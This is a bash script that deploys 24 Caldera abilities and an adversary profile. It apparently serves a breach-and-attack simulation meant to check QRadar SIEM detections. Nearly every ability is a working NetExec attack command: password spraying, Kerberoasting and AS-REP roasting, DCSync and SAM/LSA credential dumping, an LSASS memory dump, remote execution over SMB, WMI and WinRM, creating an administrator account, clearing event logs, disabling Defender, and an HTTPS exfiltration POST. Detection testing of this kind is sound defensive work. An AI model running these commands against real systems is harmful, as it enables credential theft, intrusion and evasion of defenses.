#!/bin/bash
set -e

# Detect abilities target directory
if [ -d "plugins/stockpile/data/abilities" ]; then
    BASE_DIR="plugins/stockpile/data"
elif [ -d "data/abilities" ]; then
    BASE_DIR="data"
else
    echo "[!] Run this script inside the root of your Caldera directory."
    exit 1
fi

NXC="/home/mf_ext/sb/nxc"

echo "[*] Deploying QRadar BAS Abilities into $BASE_DIR using NetExec binary at $NXC..."

mkdir -p "$BASE_DIR/abilities/discovery"
mkdir -p "$BASE_DIR/abilities/initial-access"
mkdir -p "$BASE_DIR/abilities/credential-access"
mkdir -p "$BASE_DIR/abilities/lateral-movement"
mkdir -p "$BASE_DIR/abilities/persistence"
mkdir -p "$BASE_DIR/abilities/privilege-escalation"
mkdir -p "$BASE_DIR/abilities/defense-evasion"
mkdir -p "$BASE_DIR/abilities/command-and-control"
mkdir -p "$BASE_DIR/abilities/collection"
mkdir -p "$BASE_DIR/abilities/exfiltration"
mkdir -p "$BASE_DIR/adversaries"
mkdir -p "$BASE_DIR/sources"

# --- PHASE 1: DISCOVERY ---
cat << YAML > "$BASE_DIR/abilities/discovery/1b8a0001-0001-4000-8000-000000000001.yml"
- id: 1b8a0001-0001-4000-8000-000000000001
  name: NXC Domain and Account Enumeration
  description: Executes LDAP queries via NetExec to enumerate domain users and saves them for spray attacks.
  tactic: discovery
  technique:
    attack_id: T1087.002
    name: "Account Discovery: Domain Account"
  platforms:
    linux:
      sh:
        command: |
          $NXC ldap #{target.dc.ip} -u #{domain.user} -p '#{domain.password}' -d #{domain.name} --users | awk '{print \$5}' | grep -E '^[a-zA-Z0-9._-]+$' | sort -u > /tmp/discovered_domain_users.txt
          echo "[+] Total accounts discovered: \$(wc -l < /tmp/discovered_domain_users.txt)"
        cleanup: ""
        timeout: 120
YAML

cat << YAML > "$BASE_DIR/abilities/discovery/1b8a0001-0001-4000-8000-000000000002.yml"
- id: 1b8a0001-0001-4000-8000-000000000002
  name: NXC Share and Sensitive File Discovery
  description: Performs SMB share enumeration and spidering across target subnet.
  tactic: discovery
  technique:
    attack_id: T1135
    name: "Network Share Discovery"
  platforms:
    linux:
      sh:
        command: |
          $NXC smb #{target.subnet} -u #{domain.user} -p '#{domain.password}' -d #{domain.name} --shares --spider 'C$'
        cleanup: ""
        timeout: 180
YAML

cat << YAML > "$BASE_DIR/abilities/discovery/1b8a0001-0001-4000-8000-000000000003.yml"
- id: 1b8a0001-0001-4000-8000-000000000003
  name: NXC BloodHound Graph Enumeration
  description: Executes BloodHound ingestor via LDAP to collect AD graph telemetry.
  tactic: discovery
  technique:
    attack_id: T1069.002
    name: "Permission Groups Discovery: Domain Groups"
  platforms:
    linux:
      sh:
        command: |
          mkdir -p /tmp/bas_bloodhound && cd /tmp/bas_bloodhound
          $NXC ldap #{target.dc.ip} -u #{domain.user} -p '#{domain.password}' -d #{domain.name} --bloodhound -c All --dns-server #{target.dc.ip}
          rm -rf /tmp/bas_bloodhound
        cleanup: ""
        timeout: 300
YAML

cat << YAML > "$BASE_DIR/abilities/discovery/1b8a0001-0001-4000-8000-000000000004.yml"
- id: 1b8a0001-0001-4000-8000-000000000004
  name: NXC Network Service Port Sweep
  description: Sweeps internal subnet for SMB and WinRM listeners.
  tactic: discovery
  technique:
    attack_id: T1046
    name: "Network Service Discovery"
  platforms:
    linux:
      sh:
        command: |
          $NXC smb #{target.subnet} --gen-hosts /tmp/live_smb.txt
          $NXC winrm #{target.subnet} --gen-hosts /tmp/live_winrm.txt
          rm -f /tmp/live_smb.txt /tmp/live_winrm.txt
        cleanup: ""
        timeout: 180
YAML

# --- PHASE 2: INITIAL ACCESS & AUTHENTICATION ---
cat << YAML > "$BASE_DIR/abilities/initial-access/1b8a0001-0001-4000-8000-000000000005.yml"
- id: 1b8a0001-0001-4000-8000-000000000005
  name: NXC Horizontal Password Spraying
  description: Performs a horizontal password spray against all discovered accounts.
  tactic: initial-access
  technique:
    attack_id: T1110.003
    name: "Brute Force: Password Spraying"
  platforms:
    linux:
      sh:
        command: |
          if [ ! -s /tmp/discovered_domain_users.txt ]; then
            $NXC ldap #{target.dc.ip} -u #{domain.user} -p '#{domain.password}' -d #{domain.name} --users | awk '{print \$5}' | grep -E '^[a-zA-Z0-9._-]+$' | sort -u > /tmp/discovered_domain_users.txt
          fi
          $NXC smb #{target.dc.ip} -u /tmp/discovered_domain_users.txt -p '#{spray.password}' -d #{domain.name} --continue-on-success
        cleanup: |
          rm -f /tmp/discovered_domain_users.txt
        timeout: 300
YAML

cat << YAML > "$BASE_DIR/abilities/initial-access/1b8a0001-0001-4000-8000-000000000006.yml"
- id: 1b8a0001-0001-4000-8000-000000000006
  name: NXC Account Lockout Simulation
  description: Triggers consecutive authentication failures for a test account.
  tactic: initial-access
  technique:
    attack_id: T1110
    name: "Brute Force"
  platforms:
    linux:
      sh:
        command: |
          $NXC smb #{target.dc.ip} -u #{test.lockout.user} -p 'SimulatedInvalidPass123!' -d #{domain.name} --retry 5
        cleanup: ""
        timeout: 60
YAML

cat << YAML > "$BASE_DIR/abilities/initial-access/1b8a0001-0001-4000-8000-000000000007.yml"
- id: 1b8a0001-0001-4000-8000-000000000007
  name: NXC AS-REP Roasting Extraction
  description: Queries Domain Controller for accounts without Kerberos pre-authentication.
  tactic: initial-access
  technique:
    attack_id: T1558.004
    name: "Steal or Forge Kerberos Tickets: AS-REP Roasting"
  platforms:
    linux:
      sh:
        command: |
          $NXC ldap #{target.dc.ip} -u #{domain.user} -p '#{domain.password}' -d #{domain.name} --asreproast /tmp/asrep_out.txt
          rm -f /tmp/asrep_out.txt
        cleanup: ""
        timeout: 60
YAML

# --- PHASE 3: CREDENTIAL ACCESS ---
cat << YAML > "$BASE_DIR/abilities/credential-access/1b8a0001-0001-4000-8000-000000000008.yml"
- id: 1b8a0001-0001-4000-8000-000000000008
  name: NXC Kerberoasting Service Ticket Request
  description: Requests Kerberos TGS tickets with RC4 encryption (Event 4769).
  tactic: credential-access
  technique:
    attack_id: T1558.003
    name: "Steal or Forge Kerberos Tickets: Kerberoasting"
  platforms:
    linux:
      sh:
        command: |
          $NXC ldap #{target.dc.ip} -u #{domain.user} -p '#{domain.password}' -d #{domain.name} --kerberoasting /tmp/kerb_out.txt
          rm -f /tmp/kerb_out.txt
        cleanup: ""
        timeout: 60
YAML

cat << YAML > "$BASE_DIR/abilities/credential-access/1b8a0001-0001-4000-8000-000000000009.yml"
- id: 1b8a0001-0001-4000-8000-000000000009
  name: NXC Directory Replication DCSync Extraction
  description: Simulates DRSUAPI directory replication requests against Domain Controller.
  tactic: credential-access
  technique:
    attack_id: T1003.006
    name: "OS Credential Dumping: DCSync"
  platforms:
    linux:
      sh:
        command: |
          $NXC smb #{target.dc.ip} -u #{privileged.user} -p '#{privileged.password}' -d #{domain.name} --ntds drsuapi
        cleanup: ""
        timeout: 180
YAML

cat << YAML > "$BASE_DIR/abilities/credential-access/1b8a0001-0001-4000-8000-000000000010.yml"
- id: 1b8a0001-0001-4000-8000-000000000010
  name: NXC Remote SAM and LSA Secret Extraction
  description: Extracts SAM registry hives and cached LSA secrets over SMB.
  tactic: credential-access
  technique:
    attack_id: T1003.002
    name: "OS Credential Dumping: Security Account Manager"
  platforms:
    linux:
      sh:
        command: |
          $NXC smb #{target.host.ip} -u #{privileged.user} -p '#{privileged.password}' -d #{domain.name} --sam --lsa
        cleanup: ""
        timeout: 120
YAML

cat << YAML > "$BASE_DIR/abilities/credential-access/1b8a0001-0001-4000-8000-000000000011.yml"
- id: 1b8a0001-0001-4000-8000-000000000011
  name: NXC Remote Comsvcs LSASS MiniDump
  description: Invokes rundll32 with comsvcs.dll MiniDump syntax remotely via WinRM.
  tactic: credential-access
  technique:
    attack_id: T1003.001
    name: "OS Credential Dumping: LSASS Memory"
  platforms:
    linux:
      sh:
        command: |
          $NXC winrm #{target.host.ip} -u #{privileged.user} -p '#{privileged.password}' -d #{domain.name} -x "rundll32.exe C:\windows\System32\comsvcs.dll, MiniDump 1000 C:\Windows\Temp\lsass_bas.dmp full"
          $NXC winrm #{target.host.ip} -u #{privileged.user} -p '#{privileged.password}' -d #{domain.name} -x "if exist C:\Windows\Temp\lsass_bas.dmp del /f /q C:\Windows\Temp\lsass_bas.dmp"
        cleanup: ""
        timeout: 60
YAML

# --- PHASE 4: LATERAL MOVEMENT & REMOTE INVOCATION ---
cat << YAML > "$BASE_DIR/abilities/lateral-movement/1b8a0001-0001-4000-8000-000000000012.yml"
- id: 1b8a0001-0001-4000-8000-000000000012
  name: NXC Lateral Service Execution (smbexec)
  description: Executes remote command via SMB service creation.
  tactic: lateral-movement
  technique:
    attack_id: T1021.002
    name: "Remote Services: SMB/Windows Admin Shares"
  platforms:
    linux:
      sh:
        command: |
          $NXC smb #{target.host.ip} -u #{privileged.user} -p '#{privileged.password}' -d #{domain.name} -x "whoami /all" --exec-method smbexec
        cleanup: ""
        timeout: 90
YAML

cat << YAML > "$BASE_DIR/abilities/lateral-movement/1b8a0001-0001-4000-8000-000000000013.yml"
- id: 1b8a0001-0001-4000-8000-000000000013
  name: NXC WMI Remote Process Spawning
  description: Executes remote commands via WMI triggering WmiPrvSE.exe spawning cmd.exe.
  tactic: lateral-movement
  technique:
    attack_id: T1047
    name: "Windows Management Instrumentation"
  platforms:
    linux:
      sh:
        command: |
          $NXC wmi #{target.host.ip} -u #{privileged.user} -p '#{privileged.password}' -d #{domain.name} -x "hostname && systeminfo"
        cleanup: ""
        timeout: 90
YAML

cat << YAML > "$BASE_DIR/abilities/lateral-movement/1b8a0001-0001-4000-8000-000000000014.yml"
- id: 1b8a0001-0001-4000-8000-000000000014
  name: NXC WinRM Remote Command Execution
  description: Executes commands over WinRM port 5985/5986.
  tactic: lateral-movement
  technique:
    attack_id: T1021.006
    name: "Remote Services: Windows Remote Management"
  platforms:
    linux:
      sh:
        command: |
          $NXC winrm #{target.host.ip} -u #{privileged.user} -p '#{privileged.password}' -d #{domain.name} -x "ipconfig /all"
        cleanup: ""
        timeout: 60
YAML

# --- PHASE 5: PERSISTENCE & PRIVILEGE ESCALATION ---
cat << YAML > "$BASE_DIR/abilities/persistence/1b8a0001-0001-4000-8000-000000000015.yml"
- id: 1b8a0001-0001-4000-8000-000000000015
  name: NXC Remote Scheduled Task Registration
  description: Creates a scheduled task on the target host via WinRM (Event 4698).
  tactic: persistence
  technique:
    attack_id: T1053.005
    name: "Scheduled Task/Job: Scheduled Task"
  platforms:
    linux:
      sh:
        command: |
          $NXC winrm #{target.host.ip} -u #{privileged.user} -p '#{privileged.password}' -d #{domain.name} -x "schtasks /create /tn 'BAS_Scheduled_Task' /tr 'notepad.exe' /sc once /st 23:59 /f"
          $NXC winrm #{target.host.ip} -u #{privileged.user} -p '#{privileged.password}' -d #{domain.name} -x "schtasks /delete /tn 'BAS_Scheduled_Task' /f"
        cleanup: ""
        timeout: 60
YAML

cat << YAML > "$BASE_DIR/abilities/privilege-escalation/1b8a0001-0001-4000-8000-000000000016.yml"
- id: 1b8a0001-0001-4000-8000-000000000016
  name: NXC Privileged Local User Creation
  description: Creates a test local account and appends it to Administrators group.
  tactic: privilege-escalation
  technique:
    attack_id: T1136.001
    name: "Create Account: Local Account"
  platforms:
    linux:
      sh:
        command: |
          $NXC winrm #{target.host.ip} -u #{privileged.user} -p '#{privileged.password}' -d #{domain.name} -x "net user BAS_TestAdmin P@ssw0rd9876! /add && net localgroup administrators BAS_TestAdmin /add"
          $NXC winrm #{target.host.ip} -u #{privileged.user} -p '#{privileged.password}' -d #{domain.name} -x "net user BAS_TestAdmin /delete"
        cleanup: ""
        timeout: 60
YAML

cat << YAML > "$BASE_DIR/abilities/persistence/1b8a0001-0001-4000-8000-000000000017.yml"
- id: 1b8a0001-0001-4000-8000-000000000017
  name: NXC Registry Run Key Persistence
  description: Writes a benign entry to the CurrentVersion\Run registry key.
  tactic: persistence
  technique:
    attack_id: T1547.001
    name: "Boot or Logon Autostart Execution: Registry Run Keys / Startup Folder"
  platforms:
    linux:
      sh:
        command: |
          $NXC winrm #{target.host.ip} -u #{privileged.user} -p '#{privileged.password}' -d #{domain.name} -x "reg add HKCU\Software\Microsoft\Windows\CurrentVersion\Run /v 'BAS_Diagnostic' /t REG_SZ /d 'C:\Windows\System32\cmd.exe /c echo BAS' /f"
          $NXC winrm #{target.host.ip} -u #{privileged.user} -p '#{privileged.password}' -d #{domain.name} -x "reg delete HKCU\Software\Microsoft\Windows\CurrentVersion\Run /v 'BAS_Diagnostic' /f"
        cleanup: ""
        timeout: 60
YAML

# --- PHASE 6: DEFENSE EVASION ---
cat << YAML > "$BASE_DIR/abilities/defense-evasion/1b8a0001-0001-4000-8000-000000000018.yml"
- id: 1b8a0001-0001-4000-8000-000000000018
  name: NXC Security Event Log Clearing
  description: Invokes wevtutil to clear an event log (Event 1102 / 104).
  tactic: defense-evasion
  technique:
    attack_id: T1070.001
    name: "Indicator Removal: Clear Windows Event Logs"
  platforms:
    linux:
      sh:
        command: |
          $NXC winrm #{target.host.ip} -u #{privileged.user} -p '#{privileged.password}' -d #{domain.name} -x "wevtutil cl 'Microsoft-Windows-PowerShell/Operational'"
        cleanup: ""
        timeout: 60
YAML

cat << YAML > "$BASE_DIR/abilities/defense-evasion/1b8a0001-0001-4000-8000-000000000019.yml"
- id: 1b8a0001-0001-4000-8000-000000000019
  name: NXC Defender Antivirus Tampering
  description: Attempts to disable Windows Defender real-time monitoring via PowerShell.
  tactic: defense-evasion
  technique:
    attack_id: T1562.001
    name: "Impair Defenses: Disable or Modify Tools"
  platforms:
    linux:
      sh:
        command: |
          $NXC winrm #{target.host.ip} -u #{privileged.user} -p '#{privileged.password}' -d #{domain.name} -x "powershell -Command Set-MpPreference -DisableRealtimeMonitoring \$true"
          $NXC winrm #{target.host.ip} -u #{privileged.user} -p '#{privileged.password}' -d #{domain.name} -x "powershell -Command Set-MpPreference -DisableRealtimeMonitoring \$false"
        cleanup: ""
        timeout: 60
YAML

# --- PHASE 7: PIVOTING & TUNNELING ---
cat << YAML > "$BASE_DIR/abilities/defense-evasion/1b8a0001-0001-4000-8000-000000000020.yml"
- id: 1b8a0001-0001-4000-8000-000000000020
  name: NXC Netsh Port Forwarding Proxy Configuration
  description: Configures a port proxy using Windows Netsh interface.
  tactic: defense-evasion
  technique:
    attack_id: T1090.001
    name: "Proxy: Internal Proxy"
  platforms:
    linux:
      sh:
        command: |
          $NXC winrm #{target.host.ip} -u #{privileged.user} -p '#{privileged.password}' -d #{domain.name} -x "netsh interface portproxy add v4tov4 listenport=8888 connectaddress=#{caldera.server.ip} connectport=443"
          $NXC winrm #{target.host.ip} -u #{privileged.user} -p '#{privileged.password}' -d #{domain.name} -x "netsh interface portproxy delete v4tov4 listenport=8888"
        cleanup: ""
        timeout: 60
YAML

cat << YAML > "$BASE_DIR/abilities/command-and-control/1b8a0001-0001-4000-8000-000000000021.yml"
- id: 1b8a0001-0001-4000-8000-000000000021
  name: NXC Tunnel Port Connection Probe
  description: Tests outbound connection on port 8000 back to Caldera RHEL host.
  tactic: command-and-control
  technique:
    attack_id: T1572
    name: "Protocol Tunneling"
  platforms:
    linux:
      sh:
        command: |
          $NXC winrm #{target.host.ip} -u #{privileged.user} -p '#{privileged.password}' -d #{domain.name} -x "powershell -Command Test-NetConnection -ComputerName #{caldera.server.ip} -Port 8000"
        cleanup: ""
        timeout: 60
YAML

# --- PHASE 8: DATA STAGING & EXFILTRATION ---
cat << YAML > "$BASE_DIR/abilities/collection/1b8a0001-0001-4000-8000-000000000022.yml"
- id: 1b8a0001-0001-4000-8000-000000000022
  name: NXC Sensitive Data Compression and Staging
  description: Compresses simulated files into Temp directory archive.
  tactic: collection
  technique:
    attack_id: T1560.001
    name: "Archive Collected Data: Archive via Utility"
  platforms:
    linux:
      sh:
        command: |
          $NXC winrm #{target.host.ip} -u #{privileged.user} -p '#{privileged.password}' -d #{domain.name} -x "powershell -Command \$dir=New-Item -ItemType Directory -Path C:\Windows\Temp\bas_staging -Force; Set-Content -Path \"\$dir\exfil_dummy.txt\" -Value 'CONFIDENTIAL_SIMULATED_FINANCIAL_RECORD'; Compress-Archive -Path \"\$dir\*\" -DestinationPath C:\Windows\Temp\bas_exfil_stage.zip -Force"
          $NXC winrm #{target.host.ip} -u #{privileged.user} -p '#{privileged.password}' -d #{domain.name} -x "Remove-Item -Recurse -Force C:\Windows\Temp\bas_staging, C:\Windows\Temp\bas_exfil_stage.zip -ErrorAction SilentlyContinue"
        cleanup: ""
        timeout: 60
YAML

cat << YAML > "$BASE_DIR/abilities/exfiltration/1b8a0001-0001-4000-8000-000000000023.yml"
- id: 1b8a0001-0001-4000-8000-000000000023
  name: NXC High-Entropy DNS Query Exfiltration Simulation
  description: Generates simulated base64 DNS lookup requests.
  tactic: exfiltration
  technique:
    attack_id: T1048.003
    name: "Exfiltration Over Alternative Protocol: Symmetric Encrypted Non-C2 Protocol"
  platforms:
    linux:
      sh:
        command: |
          $NXC winrm #{target.host.ip} -u #{privileged.user} -p '#{privileged.password}' -d #{domain.name} -x "nslookup dGVzdF9leGZpbF9iYXNfcXVlcnk_01.bas-simulation.internal #{target.dc.ip} 2>&1 | Out-Null; nslookup dGVzdF9leGZpbF9iYXNfcXVlcnk_02.bas-simulation.internal #{target.dc.ip} 2>&1 | Out-Null"
        cleanup: ""
        timeout: 60
YAML

cat << YAML > "$BASE_DIR/abilities/exfiltration/1b8a0001-0001-4000-8000-000000000024.yml"
- id: 1b8a0001-0001-4000-8000-000000000024
  name: NXC Direct HTTPS Outbound Exfiltration POST
  description: Performs an outbound HTTPS POST to simulated collector endpoint.
  tactic: exfiltration
  technique:
    attack_id: T1048.002
    name: "Exfiltration Over Asymmetric Encrypted Non-C2 Protocol"
  platforms:
    linux:
      sh:
        command: |
          $NXC winrm #{target.host.ip} -u #{privileged.user} -p '#{privileged.password}' -d #{domain.name} -x "powershell -Command try { Invoke-RestMethod -Uri https://#{caldera.server.ip}:8443/upload -Method Post -Body 'SIMULATED_EXFILTRATION_PAYLOAD' -SkipCertificateCheck -TimeoutSec 5 } catch { Write-Output 'POST_DISPATCHED' }"
        cleanup: ""
        timeout: 60
YAML

# --- ADVERSARY PROFILE ---
cat << 'YAML' > "$BASE_DIR/adversaries/b8e74f12-5c32-4d89-9a71-8b01c4e90001.yml"
id: b8e74f12-5c32-4d89-9a71-8b01c4e90001
name: QRadar SIEM BAS Assessment - NetExec
description: End-to-end Breach Assessment Simulation adversary running on RHEL via NetExec (nxc) to validate IBM QRadar log ingestion, DSM normalization, and CRE offense rules across 8 MITRE ATT&CK tactics.
atomic_ordering:
  - 1b8a0001-0001-4000-8000-000000000001
  - 1b8a0001-0001-4000-8000-000000000002
  - 1b8a0001-0001-4000-8000-000000000003
  - 1b8a0001-0001-4000-8000-000000000004
  - 1b8a0001-0001-4000-8000-000000000005
  - 1b8a0001-0001-4000-8000-000000000006
  - 1b8a0001-0001-4000-8000-000000000007
  - 1b8a0001-0001-4000-8000-000000000008
  - 1b8a0001-0001-4000-8000-000000000009
  - 1b8a0001-0001-4000-8000-000000000010
  - 1b8a0001-0001-4000-8000-000000000011
  - 1b8a0001-0001-4000-8000-000000000012
  - 1b8a0001-0001-4000-8000-000000000013
  - 1b8a0001-0001-4000-8000-000000000014
  - 1b8a0001-0001-4000-8000-000000000015
  - 1b8a0001-0001-4000-8000-000000000016
  - 1b8a0001-0001-4000-8000-000000000017
  - 1b8a0001-0001-4000-8000-000000000018
  - 1b8a0001-0001-4000-8000-000000000019
  - 1b8a0001-0001-4000-8000-000000000020
  - 1b8a0001-0001-4000-8000-000000000021
  - 1b8a0001-0001-4000-8000-000000000022
  - 1b8a0001-0001-4000-8000-000000000023
  - 1b8a0001-0001-4000-8000-000000000024
YAML

echo "[+] Successfully deployed 24 abilities and adversary profile with binary path /home/mf_ext/sb/nxc."
